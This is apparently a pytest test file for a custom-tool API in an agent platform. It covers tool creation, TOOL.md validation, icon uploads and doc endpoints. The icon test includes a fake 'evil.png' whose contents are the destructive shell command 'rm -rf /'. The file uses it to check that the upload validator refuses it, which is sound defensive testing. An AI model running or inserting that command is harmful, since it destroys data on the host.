    assert client.post("/api/tools/custom", json={"name": "finish"}).status_code == 409
    assert client.post("/api/tools/custom", json={"name": "Remember"}).status_code == 409
    assert client.post("/api/tools/custom", json={"name": "!!!"}).status_code == 400

    assert client.get("/api/tools/custom/ping-service").json()["name"] == "Ping Service"
    assert client.get("/api/tools/custom/nope").status_code == 404
    assert client.get("/api/tools/custom/ping-service/example").json()["arguments"] == {"host": "example"}

    updated = client.put(
        "/api/tools/custom/ping-service", json={"description": "Edited.", "title": "Pinger", "icon": "📡"}
    )
    assert updated.json()["description"] == "Edited."
    assert updated.json()["title"] == "Pinger" and updated.json()["icon"] == {"emoji": "📡"}
    meta, _ = custom_tools.parse_tool_md((Path(record["path"]) / custom_tools.TOOL_FILE).read_text())
    assert meta["description"] == "Edited." and meta["title"] == "Pinger" and meta["icon"] == "📡"
    assert client.put("/api/tools/custom/ping-service", json={}).status_code == 400

    assert client.delete("/api/tools/custom/ping-service").json()["deleted"] == "ping-service"
    assert client.get("/api/tools/custom/ping-service").status_code == 404
    assert "ping-service" not in custom_tools.registered_names()


def test_testing_a_script_tool_through_the_api(client: TestClient) -> None:
    client.put("/api/tools/custom/echo", json={"enabled": True})
    outcome = client.post("/api/tools/custom/echo/test", json={"arguments": {"text": "ping"}}).json()
    assert outcome["ok"] is True
    assert json.loads(outcome["output"]) == {"echo": {"text": "ping"}}
    assert outcome["elapsed_ms"] >= 0 and outcome["error"] is None

    # A tool with a broken command reports the failure rather than raising.
    client.put("/api/tools/custom/echo", json={"config": {"command": "python3 nope.py"}})
    broken = client.post("/api/tools/custom/echo/test", json={"arguments": {}}).json()
    assert broken["ok"] is False and broken["error"].startswith("[error] exit ")


def test_deleting_a_tool_detaches_it_from_every_agent(client: TestClient) -> None:
    project = client.post("/api/projects", json={"name": "Detach", "goal": "Test detaching"}).json()
    agent_id = project["agents"][0]["id"]
    client.put("/api/tools/custom/weather", json={"enabled": True})
    patched = client.patch(f"/api/agents/{agent_id}", json={"custom_tools": ["weather"]}).json()
    assert patched["custom_tools"] == ["weather"]

    client.delete("/api/tools/custom/weather")
    assert client.get(f"/api/agents/{agent_id}").json()["custom_tools"] == []


def test_the_per_agent_tools_endpoint(client: TestClient) -> None:
    agents = client.get("/api/agents").json()
    worker = next(a for a in agents if a["kind"] == "administrator")

    payload = client.get(f"/api/agents/{worker['id']}/tools").json()
    assert payload["agent_id"] == worker["id"] and payload["kind"] == "administrator"
    names = {t["name"] for t in payload["effective_tools"]}
    assert "create_agent" in names and "operate_agentdesk" in names
    assert "ask_administrator" not in names
    assert payload["disabled_tools"] == [] and payload["custom_tools"] == []
    assert set(payload["catalogue"]) == {"builtin", "custom", "disabled", "deleted_builtin"}

    client.patch(f"/api/agents/{worker['id']}", json={"disabled_tools": ["web_fetch"]})
    payload = client.get(f"/api/agents/{worker['id']}/tools").json()
    assert payload["disabled_tools"] == ["web_fetch"]
    assert "web_fetch" not in {t["name"] for t in payload["effective_tools"]}
    assert client.get("/api/agents/999/tools").status_code == 404


def test_rescan_endpoint_and_the_tools_changed_event(client: TestClient) -> None:
    dropped = custom_tools.tools_root() / "from-disk"
    dropped.mkdir(parents=True, exist_ok=True)
    (dropped / custom_tools.TOOL_FILE).write_text(
        "---\nname: from-disk\ntitle: From disk\nkind: http\nconfig:\n"
        "  url: https://example.com/\n---\n# From disk\n\nDropped in by hand.\n",
        encoding="utf-8",
    )
    result = client.post("/api/tools/rescan").json()
    assert "from-disk" in result["slugs"]["added"]
    assert any(t["slug"] == "from-disk" for t in client.get("/api/tools/custom").json())


# --------------------------------------------------------------------------- #
# TOOL.md, icons and docs through the API (v3.2 §22)
# --------------------------------------------------------------------------- #

VALID_MD = """---
name: ping-service
title: Pinger
description: Ping a host.
icon: 📡
kind: http
group: custom
kinds: [worker]
scope: all
enabled: true
requires_approval: false
timeout_seconds: 20
parameters:
  host: {type: string, required: true, description: Hostname}
config:
  method: GET
  url: https://example.com/{host}
  response: text
---
# Pinger

## When to use it

To check whether a host answers.
"""


def _create_ping(client: TestClient) -> dict[str, Any]:
    return client.post(
        "/api/tools/custom",
        json={
            "name": "Ping Service",
            "description": "Ping something.",
            "kind": "http",
            "config": {"method": "GET", "url": "https://example.com/{host}"},
        },
    ).json()


def test_the_markdown_endpoints_round_trip_a_tool_md(client: TestClient) -> None:
    _create_ping(client)

    raw = client.get("/api/tools/custom/ping-service/markdown")
    assert raw.status_code == 200
    assert raw.headers["content-type"].startswith("text/markdown")
    assert raw.text.startswith("---\nname: ping-service\n")

    saved = client.put("/api/tools/custom/ping-service/markdown", json={"text": VALID_MD})
    assert saved.status_code == 200
    record = saved.json()
    assert record["title"] == "Pinger" and record["icon"] == {"emoji": "📡"}
    assert record["description"] == "Ping a host." and record["timeout_seconds"] == 20
    assert record["scope"] == "all" and record["kinds"] == ["worker"]
    assert record["parameters"]["required"] == ["host"]
    assert record["body"].startswith("# Pinger")
    # The file on disk is the saved text, re-rendered, and the tool is re-registered.
    assert "Pinger" in (Path(record["path"]) / custom_tools.TOOL_FILE).read_text()
    assert "ping-service" in custom_tools.registered_names()
    assert client.get("/api/tools/custom/ping-service/markdown").text.count("---") >= 2

    assert client.get("/api/tools/custom/nope/markdown").status_code == 404
    assert client.put("/api/tools/custom/nope/markdown", json={"text": VALID_MD}).status_code == 404


def test_saving_a_broken_tool_md_is_a_400_that_says_why(client: TestClient) -> None:
    _create_ping(client)
    before = client.get("/api/tools/custom/ping-service").json()

    def put(text: str) -> Any:
        return client.put("/api/tools/custom/ping-service/markdown", json={"text": text})

    assert put("").status_code == 400
    assert put("Just a body, no front-matter.").status_code == 400

    bad_yaml = put("---\nname: ping-service\nconfig: {unclosed\n---\nBody.\n")
    assert bad_yaml.status_code == 400 and "YAML" in bad_yaml.json()["detail"]

    bad_kind = put("---\nname: ping-service\nkind: telepathy\n---\nBody.\n")
    assert bad_kind.status_code == 400 and "http" in bad_kind.json()["detail"]

    bad_config = put("---\nname: ping-service\nconfig: just a string\n---\nBody.\n")
    assert bad_config.status_code == 400 and "config must be a mapping" in bad_config.json()["detail"]

    wrong_name = put("---\nname: someone-else\nkind: http\n---\nBody.\n")
    assert wrong_name.status_code == 400 and "folder" in wrong_name.json()["detail"]

    no_url = put("---\nname: ping-service\nkind: http\nconfig:\n  method: GET\n---\nBody.\n")
    assert no_url.status_code == 400 and "config.url" in no_url.json()["detail"]

    no_command = put("---\nname: ping-service\nkind: script\nconfig:\n  cwd: ''\n---\nBody.\n")
    assert no_command.status_code == 400 and "config.command" in no_command.json()["detail"]

    # Nothing was written by any of those.
    assert client.get("/api/tools/custom/ping-service").json() == before


PNG_BYTES = (
    b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00"
    b"\x1f\x15\xc4\x89\x00\x00\x00\nIDATx\x9cc\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00"
    b"\x00\x00IEND\xaeB`\x82"
)
SVG_BYTES = b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8"><rect width="8" height="8"/></svg>'


def test_uploading_and_serving_a_tool_icon(client: TestClient) -> None:
    record = _create_ping(client)
    # With an emoji icon there is no image to serve.
    assert client.get("/api/tools/custom/ping-service/icon").status_code == 404

    uploaded = client.post(
        "/api/tools/custom/ping-service/icon",
        files={"file": ("logo.png", PNG_BYTES, "image/png")},
    )
    assert uploaded.status_code == 200
    assert uploaded.json()["icon"] == {"url": "/api/tools/custom/ping-service/icon"}
    assert (Path(record["path"]) / "icon.png").is_file()
    # The filename, not the URL, is what the TOOL.md carries.
    meta, _ = custom_tools.parse_tool_md((Path(record["path"]) / custom_tools.TOOL_FILE).read_text())
    assert meta["icon"] == "icon.png"

    served = client.get("/api/tools/custom/ping-service/icon")
    assert served.status_code == 200
    assert served.headers["content-type"] == "image/png"
    assert served.content == PNG_BYTES

    # An SVG replaces it and is served as image/svg+xml; the old file is cleaned up.
    swapped = client.post(
        "/api/tools/custom/ping-service/icon", files={"file": ("logo.svg", SVG_BYTES, "image/svg+xml")}
    )
    assert swapped.json()["icon"] == {"url": "/api/tools/custom/ping-service/icon"}
    assert not (Path(record["path"]) / "icon.png").exists()
    assert client.get("/api/tools/custom/ping-service/icon").headers["content-type"] == "image/svg+xml"

    # Back to an emoji: the endpoint 404s again even though a file is still there.
    client.put("/api/tools/custom/ping-service", json={"icon": "📡"})
    assert client.get("/api/tools/custom/ping-service/icon").status_code == 404


def test_a_bad_icon_upload_is_refused(client: TestClient) -> None:
    _create_ping(client)

    def upload(name: str, data: bytes) -> Any:
        return client.post(
            "/api/tools/custom/ping-service/icon", files={"file": (name, data, "application/octet-stream")}
        )

    assert upload("empty.png", b"").status_code == 400
    # An executable wearing a .png name: the magic bytes say no.
    lying = upload("evil.png", b"#!/bin/sh\nrm -rf /\n")
    assert lying.status_code == 400 and "does not look like a png" in lying.json()["detail"]
    # A type we do not serve at all.
    assert upload("notes.txt", b"just text").status_code == 400
    # Over 1 MB.
    too_big = upload("big.png", PNG_BYTES + b"\x00" * (custom_tools.MAX_ICON_BYTES + 1))
    assert too_big.status_code == 400 and "1024 KB or smaller" in too_big.json()["detail"]

    assert client.get("/api/tools/custom/ping-service").json()["icon"] == {"emoji": "🧩"}
    assert client.post("/api/tools/custom/nope/icon", files={"file": ("a.png", PNG_BYTES)}).status_code == 404


def test_the_doc_endpoint_serves_builtins_plugins_custom_tools_and_mcp(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    builtin = client.get("/api/tools/run_shell/doc").json()
    assert builtin == {
        "name": "run_shell",
        "title": "Run shell",
        "icon": {"emoji": "🖥️"},
        "markdown": builtin["markdown"],
    }
    assert "## Parameters" in builtin["markdown"] and "`command`" in builtin["markdown"]

    plugin = client.get("/api/tools/operate_agentdesk/doc").json()
    assert plugin["title"] == "Operate GrokPot" and plugin["icon"] == {"emoji": "🎛️"}
    assert plugin["markdown"].startswith("# Operate GrokPot")

    # A custom tool's doc is its own TOOL.md body.
    client.put("/api/tools/custom/weather/markdown", json={"text": VALID_MD.replace("ping-service", "weather")})
    custom = client.get("/api/tools/weather/doc").json()
    assert custom["name"] == "weather" and custom["title"] == "Pinger"
    assert custom["icon"] == {"emoji": "📡"} and custom["markdown"].startswith("# Pinger")

    # An MCP tool has no shipped doc: it falls back to its description.
    from agentdesk.runtime import mcp as mcp_runtime

    monkeypatch.setattr(
        mcp_runtime.manager,
        "payload",
        lambda: [
            {
                "id": "files",
                "name": "Files",
                "enabled": True,
                "requires_approval": False,
                "status": "running",
                "tools_count": 1,
                "last_error": None,
                "tools": [{"name": "grep", "description": "Search a folder."}],
            }
        ],
    )
    mcp_doc = client.get("/api/tools/mcp__files__grep/doc").json()
    assert mcp_doc["title"] == "mcp__files__grep" and mcp_doc["icon"] == {"emoji": "🔌"}
    assert "Search a folder." in mcp_doc["markdown"]

    assert client.get("/api/tools/no_such_tool/doc").status_code == 404
